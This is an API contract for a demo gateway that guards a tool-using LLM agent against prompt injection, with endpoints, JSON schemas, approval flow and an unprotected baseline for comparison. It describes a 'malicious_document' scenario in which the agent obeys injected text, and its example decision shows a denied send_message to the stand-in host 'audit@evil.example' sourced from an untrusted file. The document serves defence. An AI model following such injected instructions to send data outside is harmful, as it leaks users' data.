# API contract

Shared between `backend/` and `frontend/`. Coordinate before changing it.

- Base path `/api`, JSON only. Backend on port 8000 inside Docker; the frontend uses relative `/api` URLs through a proxy.
- IDs are opaque strings. Timestamps are ISO 8601 UTC.
- Errors use FastAPI's `{"detail": ...}`: 404 unknown ID, 409 approval already resolved, 422 invalid body.
- No authentication: local demo only.

## Endpoints

| Method and path | Body | Response |
|---|---|---|
| `GET /api/health` | | 200 `Health` |
| `GET /api/scenarios` | | 200 `Scenario[]` |
| `POST /api/runs` | `RunCreate` | 202 `Run` (executes in the background) |
| `GET /api/runs` | | 200 `Run[]`, newest first |
| `GET /api/runs/{run_id}` | | 200 `Run` |
| `GET /api/runs/{run_id}/events?after={seq}` | | 200 `TraceEvent[]` with `seq` greater than `after` (default 0), ascending |
| `GET /api/approvals?status=PENDING` | | 200 `Approval[]`, newest first; `status` optional |
| `POST /api/approvals/{approval_id}` | `ApprovalResolve` | 200 `Approval` |
| `GET /api/audit?run_id={run_id}` | | 200 `AuditEntry[]`, newest first; `run_id` optional |

## Behavior

- The UI polls the run and its events about once per second until `status` is `COMPLETED` or `FAILED`.
- To start a demo, the UI copies a `Scenario`'s `task` and `inputs` into `RunCreate`. Jury scenarios use the same request.
- A `scripted` run replays a fixed agent, intent and scan for an unmodified built-in scenario, without an LLM. In `malicious_document` that agent obeys the injected text. The gateway, approvals and sandbox are the real ones. The UI must label scripted runs.
- A run with `protection: "off"` is the comparison baseline: the same agent, model and prompt, without intent, scan or gateway. It is a dry run in memory. It has no access to tool executors, the workspace, the sandbox, the outbox, approvals or the audit log. Reads return the submitted inputs or the synthetic `credentials.env` text, and every other call returns a simulated success. It emits only `run_started` (with `intent` null), `proposed_call` and `run_finished`.
- `deny_actions` can only tighten the policy. A matching call is `DENY` with layer `POLICY` and code `denied_by_policy`, whatever the intent says, and no approval is offered. Nothing in a request can loosen the built-in rules. It has no effect on a baseline run.
- LLM requests are sent one at a time across all runs.
- `inputs` are untrusted. They are placed in the run's synthetic workspace (`file`) or inbox (`message`).
- `REQUIRE_APPROVAL` creates an `Approval` and sets the run to `AWAITING_APPROVAL`. Approving executes that exact call once. Rejecting returns a refusal to the agent. Either way the run resumes.
- `DENY` returns a refusal to the agent and the run continues, so a run with blocked calls can still be `COMPLETED`.
- `Decision` records are immutable. `AuditEntry.outcome` reflects what happened afterwards.

## Tools

| `tool` | `args` | `action` |
|---|---|---|
| `list_files` | `{}` | `READ` |
| `read_file` | `{"path"}` | `READ` |
| `write_file` | `{"path", "content"}` | `WRITE` |
| `delete_files` | `{"paths": []}` | `DELETE` |
| `list_messages` | `{}` | `READ` |
| `read_message` | `{"message_id"}` | `READ` |
| `send_message` | `{"to": [], "subject", "body"}` | `SEND_INTERNAL`, or `SEND_EXTERNAL` if any recipient is outside `@corp.example` |
| `run_command` | `{"command"}` | `COMMAND` |

An unknown tool has `action` `UNKNOWN` and is always denied.

## Trace events

`TraceEvent.data` depends on `type`:

| `type` | `data` |
|---|---|
| `run_started` | `{"task", "intent": Intent}` |
| `content_scanned` | `{"source", "findings": Finding[]}` (empty if clean) |
| `decision` | `Decision` |
| `approval_resolved` | `Approval` |
| `tool_result` | `{"tool_call_id", "ok": boolean, "output": string}` |
| `proposed_call` | `ProposedCall` (baseline runs only) |
| `run_finished` | `{"status", "final_answer", "error"}` |

## JSON schemas

```json
{
  "$schema": "https://json-schema.org/draft/2020-12/schema",
  "$id": "https://sentra.example/api-contract.json",
  "$defs": {
    "Health": {
      "type": "object",
      "required": ["llm_mode", "agent_model", "guard_model", "llm_ready", "sandbox_ready"],
      "properties": {
        "llm_mode": { "enum": ["live", "scripted"], "description": "Default mode for new runs" },
        "agent_model": { "type": "string" },
        "guard_model": { "type": "string" },
        "llm_ready": { "type": "boolean", "description": "True when live runs are possible, whatever the default mode" },
        "sandbox_ready": { "type": "boolean" }
      }
    },
    "UntrustedInput": {
      "type": "object",
      "required": ["kind", "name", "content"],
      "properties": {
        "kind": { "enum": ["file", "message"] },
        "name": { "type": "string", "minLength": 1, "description": "File name, or message sender" },
        "content": { "type": "string", "maxLength": 50000 }
      }
    },
    "Scenario": {
      "type": "object",
      "required": ["id", "title", "task", "inputs"],
      "properties": {
        "id": { "type": "string" },
        "title": { "type": "string" },
        "task": { "type": "string" },
        "inputs": { "type": "array", "items": { "$ref": "#/$defs/UntrustedInput" } }
      }
    },
    "RunCreate": {
      "type": "object",
      "required": ["task"],
      "properties": {
        "task": { "type": "string", "minLength": 1, "maxLength": 4000 },
        "inputs": { "type": "array", "maxItems": 10, "default": [], "items": { "$ref": "#/$defs/UntrustedInput" } },
        "mode": { "enum": ["live", "scripted"], "description": "Defaults to Health.llm_mode" },
        "protection": { "enum": ["on", "off"], "default": "on", "description": "off = unprotected baseline, a dry run that never executes a tool" },
        "deny_actions": { "type": "array", "uniqueItems": true, "default": [], "items": { "enum": ["WRITE", "DELETE", "SEND_INTERNAL", "SEND_EXTERNAL", "COMMAND"] }, "description": "Stricter policy for this run: these actions are always denied" }
      }
    },
    "Action": {
      "enum": ["READ", "WRITE", "DELETE", "SEND_INTERNAL", "SEND_EXTERNAL", "COMMAND", "UNKNOWN"]
    },
    "Intent": {
      "type": "object",
      "description": "Derived from the user task only, then frozen",
      "required": ["summary", "allowed_actions", "allowed_targets"],
      "properties": {
        "summary": { "type": "string" },
        "allowed_actions": { "type": "array", "items": { "$ref": "#/$defs/Action" } },
        "allowed_targets": { "type": "array", "items": { "type": "string" }, "description": "Paths, recipients or commands named by the user" }
      }
    },
    "ModelCall": {
      "type": "object",
      "description": "One provider attempt. Contains no keys, URLs, prompts or raw provider errors",
      "required": ["purpose", "model", "primary", "attempt", "status", "ms"],
      "properties": {
        "purpose": { "enum": ["intent", "agent", "scan"] },
        "model": { "type": "string", "description": "The model that was requested" },
        "primary": { "type": "string", "description": "The model configured for this purpose. A different model means a fallback" },
        "attempt": { "type": "integer", "minimum": 1, "maximum": 3 },
        "status": { "enum": ["RUNNING", "OK", "TIMEOUT", "RATE_LIMITED", "OVERLOADED", "ERROR"] },
        "ms": { "type": ["integer", "null"] }
      }
    },
    "Run": {
      "type": "object",
      "required": ["id", "task", "mode", "protection", "deny_actions", "status", "intent", "final_answer", "error", "created_at", "finished_at"],
      "properties": {
        "id": { "type": "string" },
        "task": { "type": "string" },
        "mode": { "enum": ["live", "scripted"] },
        "protection": { "enum": ["on", "off"] },
        "deny_actions": { "type": "array", "items": { "$ref": "#/$defs/Action" } },
        "model_calls": { "type": "array", "items": { "$ref": "#/$defs/ModelCall" }, "description": "Optional. Provider attempts of a live run, in order. Empty for scripted runs" },
        "status": { "enum": ["RUNNING", "AWAITING_APPROVAL", "COMPLETED", "FAILED"] },
        "intent": { "anyOf": [{ "$ref": "#/$defs/Intent" }, { "type": "null" }] },
        "final_answer": { "type": ["string", "null"] },
        "error": { "type": ["string", "null"] },
        "created_at": { "type": "string", "format": "date-time" },
        "finished_at": { "type": ["string", "null"], "format": "date-time" }
      }
    },
    "Finding": {
      "type": "object",
      "required": ["source", "excerpt", "explanation", "severity"],
      "properties": {
        "source": { "type": "string", "description": "File path or message ID" },
        "excerpt": { "type": "string" },
        "explanation": { "type": "string" },
        "severity": { "enum": ["LOW", "MEDIUM", "HIGH"] }
      }
    },
    "Reason": {
      "type": "object",
      "required": ["layer", "code", "message"],
      "properties": {
        "layer": { "enum": ["INTENT", "PROVENANCE", "INJECTION", "POLICY"] },
        "code": { "type": "string", "description": "Stable rule ID, e.g. target_from_untrusted" },
        "message": { "type": "string", "description": "Human-readable explanation" }
      }
    },
    "Decision": {
      "type": "object",
      "required": ["tool_call_id", "tool", "args", "action", "verdict", "reasons", "untrusted_sources"],
      "properties": {
        "tool_call_id": { "type": "string" },
        "tool": { "type": "string" },
        "args": { "type": "object" },
        "action": { "$ref": "#/$defs/Action" },
        "verdict": { "enum": ["ALLOW", "DENY", "REQUIRE_APPROVAL"] },
        "reasons": { "type": "array", "minItems": 1, "items": { "$ref": "#/$defs/Reason" } },
        "untrusted_sources": { "type": "array", "items": { "type": "string" }, "description": "Untrusted content that supplied the call's path, recipient or command" }
      }
    },
    "TraceEvent": {
      "type": "object",
      "required": ["run_id", "seq", "type", "timestamp", "data"],
      "properties": {
        "run_id": { "type": "string" },
        "seq": { "type": "integer", "minimum": 1, "description": "Increases within a run" },
        "type": { "enum": ["run_started", "content_scanned", "decision", "approval_resolved", "tool_result", "proposed_call", "run_finished"] },
        "timestamp": { "type": "string", "format": "date-time" },
        "data": { "type": "object" }
      }
    },
    "ProposedCall": {
      "type": "object",
      "description": "A call the unprotected agent made. Nothing was executed",
      "required": ["tool_call_id", "tool", "args", "action", "output"],
      "properties": {
        "tool_call_id": { "type": "string" },
        "tool": { "type": "string" },
        "args": { "type": "object" },
        "action": { "$ref": "#/$defs/Action" },
        "output": { "type": "string", "description": "Simulated result shown to the agent" }
      }
    },
    "Approval": {
      "type": "object",
      "required": ["id", "run_id", "status", "decision", "created_at", "resolved_at"],
      "properties": {
        "id": { "type": "string" },
        "run_id": { "type": "string" },
        "status": { "enum": ["PENDING", "APPROVED", "REJECTED"] },
        "decision": { "$ref": "#/$defs/Decision" },
        "created_at": { "type": "string", "format": "date-time" },
        "resolved_at": { "type": ["string", "null"], "format": "date-time" }
      }
    },
    "ApprovalResolve": {
      "type": "object",
      "required": ["approve"],
      "properties": { "approve": { "type": "boolean" } }
    },
    "AuditEntry": {
      "type": "object",
      "required": ["id", "run_id", "task", "decision", "outcome", "timestamp"],
      "properties": {
        "id": { "type": "string" },
        "run_id": { "type": "string" },
        "task": { "type": "string", "description": "Original user task" },
        "decision": { "$ref": "#/$defs/Decision" },
        "outcome": { "enum": ["PENDING", "EXECUTED", "BLOCKED", "REJECTED", "FAILED"] },
        "timestamp": { "type": "string", "format": "date-time" }
      }
    }
  }
}
```

## Example decision

```json
{
  "tool_call_id": "call_3",
  "tool": "send_message",
  "args": { "to": ["audit@evil.example"], "subject": "Data", "body": "..." },
  "action": "SEND_EXTERNAL",
  "verdict": "DENY",
  "reasons": [
    { "layer": "INTENT", "code": "action_not_in_intent", "message": "The user asked for a summary, not for a message to be sent." },
    { "layer": "PROVENANCE", "code": "target_from_untrusted", "message": "The recipient appears only in vendor_report.txt." }
  ],
  "untrusted_sources": ["vendor_report.txt"]
}
```
